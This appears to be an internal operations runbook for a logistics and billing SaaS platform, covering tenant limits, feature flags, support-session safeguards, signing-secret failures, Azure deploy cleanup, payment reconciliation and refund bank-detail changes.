**Raising a tenant's limit.** Tenant → Usage & limits → Add override: the limit, the new value, why, and until when (at most a year). It takes effect at once and ends by itself on that date (the tenant falls back to its plan's limit). Remove it early with a reason. Plans → Limit overrides lists what ends soon.
**Flags are not plan features.** What a plan includes (Enterprise-only BYO-Paystack, Business-only receivables ageing, …) is set in code by the tier entitlements; a flag cannot grant a plan feature to a tenant whose plan lacks it. Use a flag only to roll something out.
**Releasing a feature gradually.** Plans → Feature flags → New flag with the key the code checks (default Off), then turn it on for one plan, or for single tenants on their Usage & limits tab (with a reason). A change reaches every server within 30 seconds. If flags cannot be read, every flag counts as off. Delete a flag only once no code checks it.

### Data requests and the onboarding pipeline (platform audit Phase 5b, 2026-12-01)

**"What did we do with this data?"** Security → Data requests lists customer exports and erasures, tenant data exports and tenant deletions across every tenant, by id only. Filter by kind or date. A customer's rows go when their tenant's data is deleted; the deletion row (`TENANT_DATA_DELETED`) stays. **Deletions before 2026-12-01 were never recorded** (the record's insert always failed); for those, the tenant's `TENANT_OFFBOARDED` audit row and its `deletion_scheduled_at` are the evidence.
**Working the onboarding queue.** Give each new lead an owner and a next step from its dialog; notes there are the team's (the lead's own message stays at the top). The stat row shows where leads are waiting and for how long; "without an owner" is the list to clear first.

### Default message templates (platform audit Phase 5c, 2026-12-01)

**Changing what tenants' customers receive.** Settings → Message templates → a channel → Edit. The change reaches every tenant that has not written its own wording for that message within a minute; Reset to built-in undoes it. Variables are `{name}` (the chips show the ones each message provides). WhatsApp entries are names of templates Meta has approved; a new name must be approved in Meta first or the message fails.
**A tenant says its customers get a generic message.** Its template had a brace outside a `{variable}` (the old editor's buttons inserted `{{variable}}`). Open its Notification templates, fix or Reset to default; saves are now checked.


## Impersonation or step-up answers 503 "signing key is not configured" (2026-12-07)

**What it means.** The deployed runtime lacks one of the signing secrets (`shared/signing_secrets.py`): ~~`IMPERSONATION_SECRET` (support sessions)~~ (retired 2026-12-08: support sessions sign nothing, ADR-016), `STEP_UP_SECRET` (re-authentication before offboarding, suspension, admin changes, approvals, settings) or `AUTH_TX_SECRET` (the cookie that carries a Microsoft sign-in across its redirect; without it nobody can sign in). Until 2026-12-07 none was set anywhere and these failed as 500s (impersonation audit IM-01, IM-16, IM-17).

**Check.** `curl https://<api>/health` shows `"signing_secrets": "missing"`. The log names the variable: `ContainerAppConsoleLogs_CL | where Log_s contains "signing_secret_missing"` (Azure) or the same string in CloudWatch. The value is never logged.

**Fix.** Terraform generates both (`random_password` in `infrastructure/azure/modules/container_app` and `infrastructure/aws/modules/lambda`): re-run the deploy, or `terraform apply` for that environment. No portal step. A secret must be at least 32 characters.

**Rotating one** (`terraform apply -replace=module.container_app.random_password.step_up_secret`, or the AWS equivalent) ends what it signed: step-up grants under five minutes old, sign-ins mid-redirect. Users just repeat the step.

**Failed starts left behind.** Before the fix each failed "Impersonate" click left an open `impersonation_session` row with no start audit row; migration 103 closes those as `start_failed`, which Support sessions and Tenant 360 show.

## Support sessions: what refuses and why (impersonation audit Phase 1, 2026-12-07)

* **"Start session" asks the admin to sign in again.** Expected: starting needs step-up (IM-04). If step-up itself fails with 503 "signing key is not configured", see the section on that above (`STEP_UP_SECRET`).
* **An export or download in a support session answers 422 `IMPERSONATION_EXPORT_BLOCKED`.** By design (IMD-2): support cannot take a tenant's data out as a file. Ask the tenant to export it themselves.
* **Bank details show as `••••1234` in a support session.** By design (IMD-2). Phone and email are not masked.
* **A support session stopped working mid-way.** It ended (by any platform admin, the 30-minute expiry, the tenant's suspension or offboarding) or its starter was disabled. The platform audit log has an `IMPERSONATION_END` row with `end_reason` (`manual`, `tenant_suspended`, `tenant_offboarded`, `admin_disabled`); a disabled starter's session also stops verifying even without one.
* **What support did in a tenant** is in the platform audit log (`SUPPORT_SESSION_ACTIVITY`, filterable by tenant), not in the tenant's activity log, and every log line of the session carries `support_session_id`.
* **What support opened** (since Phase 2, 2026-12-07): Tenant 360 → Support → a session row → "Pages opened in this session", or `GET /v1/platform/impersonation/{id}/access`; table `support_session_access`. Log lines also carry `impersonated_by`. A gap in the record while requests succeeded means the write failed: look for the warning `Support session access record failed` (and the `audit_write` failure metric) (the request itself is not failed for it). AWS records nothing yet (IM-12).
* **A session ended with `end_reason = 'abandoned'`.** The admin reloaded or closed the tab mid-session; the console ended it on its next load. Expected, not an incident.

## Support sessions since the session model changed (impersonation audit Phase 3, 2026-12-08)

* **Every session open at the deploy ended with `end_reason = 'session_model_changed'`.** Migration 106 ends them, with one `IMPERSONATION_END` platform audit row each (`actor_id` NULL), because their tokens are no longer accepted. The admin starts a new one. Expected once.
* **The console dropped out of a session with "This support session has ended."** A tenant request answered 401 `SUPPORT_SESSION_ENDED`: the session ended (see the `end_reason` above), expired, or the `X-Support-Session` id was not this admin's. Another admin's id also writes a `permission_refused` security event with reason `not_session_owner`; check Security events for that admin if it was not a stale tab.
* **No "Impersonate" button on Tenant 360.** On AWS by design (IMD-6): `GET /v1/platform/me` returns `support_sessions_available: false`. On Azure, check the caller has the support permission and the tenant is active.
* **Start answers 422 `NO_PLATFORM_DIRECTORY_ENTRY`.** The caller is a platform admin in the identity provider but has no `platform_user` row; add them in Platform admins.
* **Records made in a session show user `00000000-0000-4000-8000-00000000c0de`.** That is the support identity (IMD-5), not a tenant user; the platform audit log says which admin it was.

## Azure revisions: only the live one stays active (2026-12-08, master plan 7.324)

* **Each deploy deactivates the API and Entra claims revisions that take no traffic** before `terraform apply` (`_deploy-azure-env.yml`, "Deactivate idle revisions before Terraform"). Until then a dev deploy left every past revision active and billed. Expect one active revision per app; `az containerapp revision list -g <rg> -n <app> --all -o table` still lists the rest as inactive.
* **Rolling back** with `rollback-azure.yml` reactivates an inactive revision as before. A revision from before PR #268 (2026-12-08) references the removed `impersonation-secret` and cannot be reactivated; redeploy an older tag instead.
* **"Could not deactivate …" warning in the deploy log.** The deploy carried on. If the following `terraform apply` then fails on a secret still in use, deactivate the named revision with `az containerapp revision deactivate` once and re-run the deploy.

## Money left behind by the journey audit Phase 0 leaks (2026-12-08)

Phase 0 stops three leaks:
- **CU-01:** DVA transfers with no pending quote vanished.
- **CU-02:** storage fees were charged on expired notes that had been re-issued.
- **CU-08:** card and DVA payments were refused as `carryover_already_applied` after the customer paid.

Fixing the code does not repair what already happened. To list it, run once per environment after the deploy:

```bash
az containerapp exec -g shipx-dev-rg -n shipx-dev-api \
  --command "python3 scripts/reconcile_money_phase0.py --out /tmp/phase0.csv"
```

The script is read-only. It prints counts per kind, writes a CSV, and exits 1 if any tenant's check failed (an `error` row). Read the CSV from the same container.

| `kind` | What it is | What to do |
|---|---|---|
| `gateway_receipt` | Paystack took the money (a `platform_fee_ledger` row), but no `payment_record` and no held receipt covers it. | Confirm the transaction in the Paystack dashboard. Then record the payment against the right invoice, with the reference in the note, or refund it through Paystack. If it was refused because a carryover moved the debt, pay the target invoice. |
| `storage_fee` | A day's storage fee on an invoice billing an expired note after it was re-issued. `overcharge_ngn` is charged minus what the cartons held that day come to. Notes still in grace count as held, so the estimate errs low. | Where every storage fee on the invoice is an overcharge, waive them (`POST /v1/billing/{id}/storage-fees/waive`). That route waives all of an invoice's storage fees, so where only some days are overcharged, credit the customer `overcharge_ngn` instead. Tell the customer either way. |
| `error` | That tenant's check failed (`detail` is the exception type). | Re-run. If it repeats, check the tenant's data with the logs (ids only). |

Each correction is a person's decision with an audit trail. The script never applies one. Agree each one with the owner before applying it.

**Held DVA transfers from now on.** These are `dva_unapplied_receipt` rows with `status = 'open'`. Staff and the tenant admin get "Bank transfer received but not applied", with the amount, the Paystack reference and the reason, linked to the invoice (or the customer when there was no quote). Apply the money (record the payment, reference in the note) or return it, then set `status = 'resolved'`, `resolved_at`, `resolved_by` and `resolution_note`. There is no UI yet: automatic allocation waits on owner decision JD-1.

**A customer says a second transfer to the same account was not applied.** Look for an open receipt with their `gateway_transaction_id`. Since Phase 0, a partial transfer keeps the quote, so the rest settles on its own.

**A DVA shows `active_split_code` after its quote settled.** Paystack refused the reroute to the tenant's subaccount. The log line has `dva=<id>`. A later transfer will split by the stale share, sending everything above it to ODUM (checked in Paystack test mode, 2026-12-08). Re-issue a quote or reattach the subaccount with `POST /dedicated_account/split`.

## Unquoted DVA transfers and online release notes (journey audit Phase 1a, 2026-12-08)

**A customer paid to their account number without a quote.** Since Phase 1a it pays their oldest unpaid invoices, less the standard verification fee, and the customer gets a receipt. Nobody needs to act unless:
- **"Bank transfer received but not applied"** (held receipt): `no_open_invoice` (nothing was owed), `below_fee` (the transfer was no larger than the fee), or `invoice_not_payable` (every invoice refused). Apply or return it as before, then resolve the row.
- **`dva_transfer_credit`**: the transfer paid every unpaid invoice and the surplus is an overpayment refund set to credit the next invoice. Review it under Refunds like any other.

**The fee on an unquoted transfer.** On an ODUM-managed account the whole transfer reached the tenant, so the fee ledger row is `billed_to_tenant`, and the tenant pays it on its next ShipX invoice. The line reads "Verification fees on N bank transfers received without a quote", from the `dva_fee` usage charge the billing job adds from the 2nd of the month. A tenant who disputes it: the ledger rows (`status = 'billed_to_tenant'`, that month) list each transfer. On Enterprise (own Paystack) ODUM's standing split took it, and a mismatch alerts as split tampering.

**`release_note_needs_staff` ("Paid online: issue the release note for INV-…").** An online payment paid the invoice but the automatic release note failed: check the default warehouse and the cartons, then issue the note from the invoice. Nothing is sent when the goods are not at the warehouse yet. The note is issued by staff on arrival, as before.

**Release notes issued by the system** show `issued_by` empty and an audit row with `actor_role = system`.

## Refunds waiting for the customer, and changing a refund's bank account (journey audit Phase 1c, 2026-12-08)

**Refunds now wait for the customer.** An overpayment, a CBM correction or a claim's compensation opens a refund that asks the customer, in the portal, to choose credit or a bank transfer and to give their account. The staff refund page shows "Waiting for the customer's choice" until they answer. Staff get a bell notice ("refund_choice_received") when they do. You can still review and settle a waiting refund (for example, when the customer told you by phone); settling uses the method you pick.

**The customer can answer only once.** This is deliberate: someone with brief access to a customer's session must not be able to redirect a payout. A bank answer sends the customer an SMS or email naming the bank and the last four digits, so a customer who did not give them can tell you at once.

**A customer asks to change the account** (or says they never gave it):
1. Confirm it is the customer, through a channel you already hold for them (the phone number on file), not the one the request came from.
2. If the refund is already `processed`, the money has gone: handle it with the bank, outside the app.
3. For any pre-payout non-credit refund (`pending_review`, `pending_approval`, or `approved`), update the account directly via **"Update bank details"** on the refund page (`PATCH /v1/refunds/{id}/bank-details`) with a mandatory `reason`. The account is stored encrypted, logged under `UPDATE_BANK_DETAILS` with masked PII, and sends the customer an immediate SMS/email/bell confirmation naming the bank and the last four digits.
4. If the refund must be cancelled/rejected instead (including an `approved` overpayment or CBM-correction refund before disbursement), rejecting it atomically restores `billing.amount_paid_ngn` (`restore_overpayment_refund`), flipping the invoice back to `overpaid` so customer funds are never stranded and a new refund can be raised if needed.

**Messages the customer gets** for each refund: a prompt when an automatic refund opens awaiting their choice (`refund_awaiting_choice`), the bank-details confirmation (`refund_bank_details_received`), and then one of approved, credited, paid (with the transfer reference) or not approved (with the reason). WhatsApp templates for these need a one-time Meta submission (`scripts/create_wa_templates.py`); until approved, the messages go by SMS.

